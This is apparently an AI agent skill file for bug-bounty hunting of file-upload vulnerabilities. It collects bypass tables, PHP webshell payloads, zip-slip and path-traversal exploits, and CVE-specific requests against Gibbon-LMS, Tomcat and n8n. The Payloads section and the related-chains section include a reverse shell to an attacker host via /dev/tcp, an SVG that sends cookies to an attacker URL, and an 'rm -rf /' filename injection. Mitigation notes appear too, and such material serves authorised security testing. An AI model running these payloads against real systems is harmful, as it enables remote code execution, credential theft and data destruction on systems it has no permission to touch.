---
name: file-upload
description: "Hunt file upload bugs — RCE via webshell, XSS via SVG/HTML, SSRF via XXE in DOCX, path traversal via filename. Bypass tables (10 techniques): double extension (shell.php.jpg if server checks last ext only), magic bytes spoofing (PNG header on PHP), null byte (shell.php\0.jpg), case (PHP, .Php, .pHP), .htaccess upload to enable execution, SVG with <script>, HTML/SVG XSS, DOCX with embedded XXE, ZIP slip (../../../etc/passwd in archive), polyglot files. Detection: any /upload, /avatar, /profile-picture, /attachment, /import endpoint. Test: upload PHP/JSP/ASPX shells, request via direct URL, check response. Validate: actual code execution (whoami output) for RCE; reflected XSS in profile-photo URL. Use when testing file upload features, avatar/attachment endpoints, import/export functions, XML/DOCX/ZIP processors. Real paid examples."
---

# file-upload — consolidated hunting skill

> **Consolidated skill.** Collected into one place from: `hunt-file-upload`, `bug-bounty §File Upload`.
> Original `hunt-*`/`*-hunter-agent` skills moved to `~/.claude/skills/.trash/`; the `bug-bounty`/`bb-local-toolkit`/`sec-88` mega-skills were mined but left intact.

# ═══ Part 1 — Deep hunting skill (from file-upload) ═══

## 9. FILE UPLOAD

### Content-Type Bypass
```
filename=shell.php, Content-Type: image/jpeg  → server trusts Content-Type
filename=shell.phtml, shell.pHp, shell.php5   → extension variants
```

### File Upload Bypass Techniques (10 techniques)

| Attack | How | Prevention |
|---|---|---|
| Extension bypass | `shell.php.jpg`, `shell.pHp`, `shell.php5` | Allowlist + extract final extension |
| Null byte | `shell.php%00.jpg` | Sanitize null bytes |
| Double extension | `shell.jpg.php` | Only allow single extension |
| MIME spoof | Content-Type: image/jpeg with .php body | Validate magic bytes, not MIME header |
| Magic bytes prefix | Prepend `GIF89a;` to PHP code | Parse whole file, not just header |
| Polyglot | Valid as JPEG and PHP | Process as image lib, reject if invalid |
| SVG JavaScript | `<svg onload="...">` | Sanitize SVG or disallow entirely |
| XXE in DOCX | Malicious XML in Office ZIP | Disable external entities |
| ZIP slip | `../../../etc/passwd` in archive | Validate extracted paths |
| Filename injection | `; rm -rf /` in filename | Sanitize + use UUID names |

### Magic Bytes Reference

| Type | Hex |
|---|---|
| JPEG | `FF D8 FF` |
| PNG | `89 50 4E 47 0D 0A 1A 0A` |
| GIF | `47 49 46 38` |
| PDF | `25 50 44 46` |
| ZIP/DOCX/XLSX | `50 4B 03 04` |

### Stored XSS via SVG
```xml
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(document.domain)</script>
</svg>
```

---

## Related Skills & Chains

- **`rce`** — File upload is the most common path to RCE on classic PHP/JSP/ASPX stacks once you find a directly-served upload directory or a deserializer-fed processor. Chain primitive: polyglot `GIF89a;<?php system($_GET['c']);?>` bypasses magic-byte check + `.phtml` extension bypasses allowlist → `GET /uploads/shell.phtml?c=id` → RCE; or PHP `phar://` upload to a sink calling `file_exists()` on the attacker-controlled path → PHP object deserialization → RCE.
- **`xxe`** — Office formats (DOCX/XLSX/PPTX), SVGs, and SOAP attachments are XML inside a ZIP — every upload-and-parse feature is a latent XXE candidate. Chain primitive: upload DOCX whose `[Content_Types].xml` or `word/document.xml` includes a parameter-entity DTD pointing at attacker-controlled DTD → blind XXE OOB file read → exfil `/etc/passwd` or `web.config` via the document parser.
- **`xss`** — SVGs, HTML files, and PDFs uploaded then served on the same origin are stored-XSS factories. Chain primitive: upload SVG with `<script>fetch('//attacker/?'+document.cookie)</script>` → victim views attachment at `app.target.com/uploads/x.svg` (same origin, not sandboxed) → cookie theft → ATO via session hijack.
- **`ssrf`** — Image-processing libraries (ImageMagick, ffmpeg) fetch remote URLs from inside the uploaded file. Chain primitive: upload an SVG/MVG with `<image xlink:href="http://169.254.169.254/latest/meta-data/iam/security-credentials/">` or ffmpeg `concat:http://internal/...` → SSRF to AWS IMDS → cloud creds; the ImageTragick CVE-2016-3714 family is still alive on legacy farms.
- **`security-arsenal`** — Reach for the file-upload bypass tree: 10-row extension/MIME/magic-byte bypass table (double-ext, null-byte, case variants, `.phtml`/`.phar`/`.php5`/`.pht`, `.htaccess` upload to re-enable handlers, `web.config` upload on IIS), SVG/MVG/SVGZ payloads, DOCX-XXE templates, ZIP-slip path traversal in archives, polyglot generators.
- **`triage-validation`** — Apply the Reproducibility Gate. A file successfully uploaded but never served, never executed, never parsed by anything is not a finding — it's a write-only blob. Critical RCE requires the actual `whoami` round-trip from the uploaded shell; stored XSS requires the popup firing in a victim browser, not just the file existing on disk.

---

# ═══ Part 2 — Field notes (from bug-bounty) ═══

## File Upload

### File Upload Bypass Table

| Bypass | Technique |
|--------|-----------|
| Double extension | `file.php.jpg`, `file.php%00.jpg` |
| Case variation | `file.pHp`, `file.PHP5` |
| Alternative extensions | `.phtml`, `.phar`, `.shtml`, `.inc` |
| Content-Type spoof | `image/jpeg` header with PHP content |
| Magic bytes | `GIF89a; <?php system($_GET['c']); ?>` |
| .htaccess upload | `AddType application/x-httpd-php .jpg` |
| SVG XSS | `<svg onload=alert(1)>` |
| Race condition | Upload + execute before cleanup runs |
| Polyglot JPEG/PHP | Valid JPEG that is also valid PHP |
| Zip slip | `../../etc/cron.d/shell` in filename inside archive |

### Magic Bytes Reference
| Type | Hex |
|------|-----|
| JPEG | `FF D8 FF` |
| PNG | `89 50 4E 47 0D 0A 1A 0A` |
| GIF | `47 49 46 38` |
| PDF | `25 50 44 46` |
| ZIP/DOCX/XLSX | `50 4B 03 04` |

---

## Related sec-88 references (left in place, not dismantled)

- `~/.claude/skills/sec-88/references/features-abuse.md`


# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `file-upload.md`

## Cross-references (full text lives in the sibling skill)

- `beyondtrust-remote-support-mrs-origin-spoofing.md` — primary home: `rce` skill
- `big-binary-files-upload-postgresql.md` — primary home: `sqli` skill
- `disable_functions-bypass-imagick-less-than-3.3.0-php-greater-than-5.4-exploit.md` — primary home: `command-injection` skill
- `imagemagick-security.md` — primary home: `rce` skill
- `svg-sanitizer-bypasses.md` — primary home: `xss` skill
- `xxe-xee-xml-external-entity.md` — primary home: `xxe` skill

## Cards

<!-- card:file-upload.md -->
### ▸ File Upload
*source: `methodology/cards/vuln/file-upload.md`*

# File Upload

`pentesting-web/file-upload/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/file-upload/README.md)

> Insecure file-upload handling lets an attacker land executable or malicious content (webshell, XSS, SSRF, XXE, file-read/write) on the server or a trusted serving origin, typically escalating to RCE.

## Fire when you see (fingerprints)
- Any <input type=file>, avatar/profile picture upload, document/report import, bulk import, ZIP/TAR import, video upload, PDF/report generator
- multipart/form-data POST with filename= part and Content-Type part
- Upload responses that disclose stored path (e.g. /storage/files/<name>, /uploads/<name>, /files/avatars/<name>)
- URL-fetch import fields (server pulls a user-supplied URL via wget/curl)
- Direct-to-bucket flows: backend returns S3/GCS POST policy or SigV4 pre-signed URL (x-amz-algorithm, x-amz-credential, x-amz-signature, policy base64)
- Server banners/producers: Jetty $JETTY_BASE/webapps, uWSGI .ini, Tomcat webapps, ImageMagick/PHP-GD, ffmpeg (Lavf/ User-Agent on callback, TCPDF Producer field), Axis2 /services/ endpoints
- Archive-extracting uploads (ZIP/TAR auto-decompress, backup restore)
- Framework artifacts: Laravel Filemanager (unisharp), Gibbon-LMS rubrics_visualise_saveAjax.php, n8n /form/ webhooks, Rails Active Storage direct uploads


## Detection
- Enumerate accepted extensions and whether validation is on extension, Content-Type header, magic bytes, or re-encoding
- Upload benign file, locate the served URL and whether stored name = original filename
- Inspect FINAL response headers at the object URL (both app origin and CDN/storage): Content-Type, Content-Disposition, X-Content-Type-Options
- Request the same object with recognized, unrecognized and mismatched extensions; compare inline vs forced-download
- For direct-to-bucket: capture the policy/pre-signed URL, base64-decode the policy, inspect conditions (starts-with, content-length-range, acl, Content-Type)
- Fingerprint image processors via output metadata (TCPDF Producer, PNG/JPEG re-encode behavior)
- Race test: fire the upload POST plus ~5 concurrent GETs to the predicted URL (Turbo Intruder single gate) to catch store-before-validate windows


## Exploitation
- Extension-filter bypass: case variation (.pHp, .PhAr), double extension (file.png.php), trailing special chars (file.php%20 %00 %0a %0d%0a / . .... ), exec-before-valid (file.php.png on misconfigured Apache), NTFS ADS (file.asax:.jpg, file.asp::$data), filename-length truncation (AAA..A.php)
- Trailing-dot normalization bypass (shell.php. -> shell.php) e.g. UniSharp Laravel Filemanager CVE-2024-21546 with valid PNG magic + PHP payload
- Content-Type bypass: set part header to image/png, text/plain, application/octet-stream; also malformed values (image/, image//svg+xml) that validator cannot parse but storage preserves -> stored XSS when served inline without nosniff
- Magic-number bypass: prepend real image bytes or embed payload in EXIF comment / append <?php ... ?> to PNG
- Survive image re-compression/resize via PNG PLTE / IDAT / tEXt chunk payloads (PHP-GD imagecopyresized/resampled/thumbnailImage)
- Server-side config/code injection via upload: Jetty *.xml/*.war auto-processed in webapps -> RCE; uWSGI .ini @(exec://cmd) magic vars; Nginx include file (headers.conf) replaced + reload -> routing injection
- Arbitrary file write via path traversal in destination param, incl. gzip body (Tomcat JSP drop), Axis2 uploadFile jobDirectory traversal, Gibbon-LMS unauth img+path write
- Archive abuse: zip/tar symlink to read linked files; evilarc directory-traversal entries (../../../var/www/html/shell.php); ZIP NUL-byte filename smuggling (shell.php\x00.pdf); stacked/concatenated ZIP parser disagreement; backup-restore config write (Barracuda ESG)
- Polyglots (GIFAR, PDF+PHP, valid-JSON-as-PDF via mmmagic/pdflib/file size tricks) to pass type screening
- Content-Type/body-parser confusion: send application/json with fake files.filepath pointing at /etc/passwd or /proc/self/environ -> arbitrary file read (n8n CVE-2026-21858); Rails Active Storage + libvips MATLAB/HDF5 parser confusion -> arbitrary file read oracle
- ImageTragick (ImageMagick 7.0.1-1 MVG fill url() | bash) -> RCE; ffmpeg HLS playlist in uploaded video -> SSRF / local file read (concat:/subfile/file:)
- wget URL-fetch truncation (A*232+.php+.gif -> local name ends .php); wget needs --trust-server-names for redirect trick


## Escalation
- Webshell drop -> RCE (ASP/ASPX/PHP/JSP depending on served dir)
- Stored SVG/HTML/JS upload -> stored XSS on serving origin, Service Worker abuse, SSRF, XXE, open redirect
- Response-side MIME/Content-Disposition confusion -> stored same-origin XSS even with attachment disposition (Chrome/FF execute application/javascript responses); Koa attachment() rewriting Content-Type
- Direct-to-bucket weak policy: starts-with $key '' -> overwrite arbitrary objects; Content-Type text/html served inline on company subdomain -> JS execution; signing-endpoint abuse (key=../../.., bucket-root GET ListBucket, signing oracle)
- Arbitrary file read -> read app secrets/config -> forge admin session -> enable command-execution node -> RCE (n8n chain); Rails recovered signing key -> public_send dynamic dispatch -> RCE
- Arbitrary file write under webroot -> unauth RCE; NTFS junction redirects writes into C:\xampp\htdocs
- Crawler/scanner auto file-input handling (Burp CVE / HackerOne 3712279) -> local arbitrary file write to Startup folder -> code execution on operator machine


## Bypasses
- Uppercase/mixed-case extensions, double extensions, null byte, trailing dot/space/CRLF, junk between extensions
- Magic-byte prefix + payload in metadata to beat file command
- %2f / %2F / %252f encoding to beat substring '../' checks before urldecode (TCPDF, upload path params)
- image/jpegz;text/html Content-Type to beat starts-with image/jpeg S3 policy
- ZIP NUL truncation and stacked-EOCD parser disagreement between validator and extractor
- application/json body to skip multipart enforcement (parser-differential)
- Content-Type image/ or image//svg+xml that validator can't parse but storage stores


## Payloads
```
file.png.php | file.php%00.png | file.asp::$data | AAAA...(232)....php.png
exiftool -Comment="<?php system($_POST['cmd']); __halt_compiler();" img.jpg
echo '<?php system($_REQUEST["cmd"]); ?>' >> img.png
curl target/Gibbon-LMS/modules/Rubrics/rubrics_visualise_saveAjax.php -d 'img=image/png;x,<b64>&path=shell.php&gibbonPersonID=0000000001'
[uwsgi] body = @(exec://curl http://collaborator.oast/) ; extra=@(exec://whoami)
z.writestr('../../../../../var/www/html/shell.php','<?php system($_REQUEST["cmd"]);?>')  (evilarc-style zip-slip)
POST /fileupload?token=..%2f..%2f..%2fopt%2ftomcat%2fwebapps%2fROOT%2Fjsp%2F&file=shell.jsp  (Content-Encoding: gzip body)
{"files":{"document":{"filepath":"/etc/passwd","mimetype":"image/png","originalFilename":"x.png"}}}  (n8n JSON parser confusion)
ImageTragick MVG: fill 'url(https://127.0.0.1/x.jpg"|bash -i >& /dev/tcp/ATTACKER/PORT 0>&1|touch "h)'
ffmpeg HLS .avi: #EXTINF then concat:http://OAST/header.m3u8|file:///etc/passwd
filename=../../../tmp/lol.png | filename=<svg onload=alert(document.domain)> | filename=sleep(10)-- -.jpg | filename=; sleep 10;
```


## Tools
- Upload Bypass (github.com/sAjibuu/Upload_Bypass)
- PayloadsAllTheThings Upload insecure files
- mod0BurpUploadScanner
- fuxploider
- portswigger/upload-scanner Burp extension
- exiftool
- evilarc (github.com/ptoomey3/evilarc)
- synacktiv astrolock PLTE/IDAT/tEXt PNG payload generators
- neex/ffmpeg-avi-m3u-xbin (gen_xbin_avi.py)
- Burp Hackvertor (gzip body), Turbo Intruder (race), hex editors (bless/bvi/wxHexEditor) for ZIP NUL smuggling
- metasploit rails_activestorage_vips_rce


## Notes
- Magic header bytes: PNG \x89PNG\r\n\x1a\n...IHDR, JPG \xff\xd8\xff
- Top-10 by type: ASP/PHP=webshell, SVG=XSS/SSRF/XXE, GIF=XSS/SSRF, CSV=CSV injection, XML=XXE, AVI=LFI/SSRF(ffmpeg), HTML/JS=XSS/redirect, PNG/JPEG=pixel-flood DoS, ZIP=RCE via LFI, PDF/PPTX=SSRF/blind XXE
- Upload eicar string to probe for AV; check size limits
- Store-first-validate-later race: file reachable/executable in window between write and unlink
- Mitigations recur: canonicalize path + enforce descendant of allow-listed base, reject .. / absolute / drive / UNC, generate server-side filenames, re-identify MIME server-side after upload, serve user content from separate non-executable origin, deny-execute ACLs, same parser for validate+extract


## Related
- pentesting-web/file-inclusion/README.md (LFI to execute uploaded shell, zip:// phar://)
- xss-cross-site-scripting (SVG XSS, Service Workers, PDF injection)
- xxe-xee-xml-external-entity (SVG/XMP/PDF XXE)
- ssrf-server-side-request-forgery
- open-redirect (SVG)
- race-condition
- network-services-pentesting: nginx, iis, adobe-coldfusion, geonetwork, imagemagick-security, ruby-tricks
- HackTricks Cloud AWS S3 unauthenticated enum
- 403-and-401-bypasses (batched-RPC identity leak), command-injection, login-bypass



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- `.htaccess` / ASP `web.config` upload-to-enable-execution trick: raw's "Special extension tricks" section says that on a PHP server you can upload a crafted `.htaccess` (and on IIS a `.config`) to make the server execute an otherwise-allowed extension as code. The card lists extensions and the 'exec-before-valid on misconfigured Apache' bypass but never mentions dropping a config file (.htaccess/.config) as its own RCE primitive. A hunter relying on the card would not try the .htaccess route. Card should add an Exploitation bullet: upload `.htaccess` (AddType/SetHandler) or `.config` to turn an allowed-extension upload into code execution.
- ImageMagick PNG `tEXt` 'profile' chunk arbitrary local-file-read (raw line 663, distinct from ImageTragick RCE): ImageMagick returns local file contents via a `profile` tEXt chunk when it re-serves the processed image. The card has ImageTragick MVG->RCE but not this separate file-read oracle. Card should note it under image-processor abuse / arbitrary-file-read.
- Windows filename info-disclosure/DoS family (raw 'Other Tricks' 128-135): reserved device names (CON, PRN, AUX, NUL, COM1-9, LPT1-9), invalid-char names (`|<>*?`), `.`/`..`/`...` filenames (Apache-on-Windows writing a file in the parent dir), undeletable `…:.jpg` NTFS name, and the duplicate/concurrent-same-name + existing-name info-disclosure probes. Card keeps NTFS ADS for extension bypass but drops these filename-based info-disclosure/collision tricks entirely.

---

